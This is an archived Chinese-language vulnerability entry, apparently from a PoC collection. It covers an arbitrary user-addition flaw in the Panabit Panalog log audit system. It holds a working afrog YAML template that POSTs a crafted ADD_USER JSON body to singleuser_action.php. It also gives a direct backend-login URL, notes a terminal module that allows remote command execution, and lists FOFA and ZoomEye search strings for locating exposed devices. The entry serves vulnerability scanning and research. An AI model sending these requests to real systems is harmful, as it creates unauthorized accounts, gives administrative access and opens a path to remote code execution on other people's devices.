---
title: 'panabit-singleuser-action-adduser: panabit日志审计 singleuser_action.php 任意用户添加漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: panabit日志审计
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-singleuser-action-adduser.yaml
biupoc_url: https://poc.biu.life/ti/tfZLJru5_gEqMV8MXgN08rqZ8_o4pFEQPtNwNIgX1Cw9iWCimQ519v5rLV-Gzdhs2Kera7Epo-vG0hrO0io9xt6qlmh097tWmcpFCpGjINmvS8sMuXYZu-371KtOoBgGRgdIhmUyVddBjEpa1Dw
references:
- https://cn-sec.com/archives/2158629.html
- https://cn-sec.com/archives/2164783.html
- https://www.cnblogs.com/hetianlab/p/18061378
- https://stack.chaitin.com/poc/detail/4216
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Panalog/%E5%8C%97%E4%BA%AC%E6%B4%BE%E7%BD%91%E8%BD%AF%E4%BB%B6%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8Panabit-Panalog%E5%A4%A7%E6%95%B0%E6%8D%AE%E6%97%A5%E5%BF%97%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9Fsprog_upstatus.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# panabit-singleuser-action-adduser: panabit日志审计 singleuser_action.php 任意用户添加漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tfZLJru5_gEqMV8MXgN08rqZ8_o4pFEQPtNwNIgX1Cw9iWCimQ519v5rLV-Gzdhs2Kera7Epo-vG0hrO0io9xt6qlmh097tWmcpFCpGjINmvS8sMuXYZu-371KtOoBgGRgdIhmUyVddBjEpa1Dw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：panabit日志审计
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

panabit日志审计存在 singleuser_action.php 任意用户添加漏洞，后台弱存在终端命令模块可rce。
访问 https://x.x.x.x/singlelogin.php?userId=26062 即可进入后台fofa: app="Panabit-Panalog"
zoomeye: app:"Panabit-Panalog"

## PoC

```yaml
id: panabit-singleuser-action-adduser

info:
  name: panabit日志审计 singleuser_action.php 任意用户添加漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    panabit日志审计存在 singleuser_action.php 任意用户添加漏洞，后台弱存在终端命令模块可rce。
    访问 https://x.x.x.x/singlelogin.php?userId=26062 即可进入后台

    fofa: app="Panabit-Panalog"
    zoomeye: app:"Panabit-Panalog"
  tags: panabit,adduser
  created: 2023/10/30

set:
  randInt: randomInt(10000, 99999)
  randName: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /singleuser_action.php
      headers:
        Content-Type: application/json
      body: |
        {"syncInfo": { "user": { "userId": "{{randInt}}", "userName": "{{randName}}", "employeeId": "119", "departmentId": "119", "departmentName": "119", "coporationId": "119", "corporationName": "119", "userSex": "1",  "userDuty": "119", "userBirthday": "119", "userPost": "119", "userPostCode": "119", "userAlias": "119", "userRank": "119", "userPhone": "119", "userHomeAddress": "119", "userMobilePhone": "119", "userMailAddress": "119", "userMSN": "119", "userNt": "119", "userCA": "119", "userPwd": "119", "userClass": "119", "parentId": "119", "bxlx": "119" },"operationType": "ADD_USER" } }
    expression: |
      response.status == 200 &&
      response.body.bcontains(b"{\"yn\":\"yes\",\"str\":\"OK\"}")
expression: r0()
```

独立文件：[`pocs/2025/2025_panabit-singleuser-action-adduser-panabit日志审计-singleuser-action-php-任意用户添加漏洞.yaml`](../../pocs/2025/2025_panabit-singleuser-action-adduser-panabit日志审计-singleuser-action-php-任意用户添加漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-singleuser-action-adduser.yaml
- https://cn-sec.com/archives/2158629.html
- https://cn-sec.com/archives/2164783.html
- https://www.cnblogs.com/hetianlab/p/18061378
- https://stack.chaitin.com/poc/detail/4216
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Panalog/%E5%8C%97%E4%BA%AC%E6%B4%BE%E7%BD%91%E8%BD%AF%E4%BB%B6%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8Panabit-Panalog%E5%A4%A7%E6%95%B0%E6%8D%AE%E6%97%A5%E5%BF%97%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9Fsprog_upstatus.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
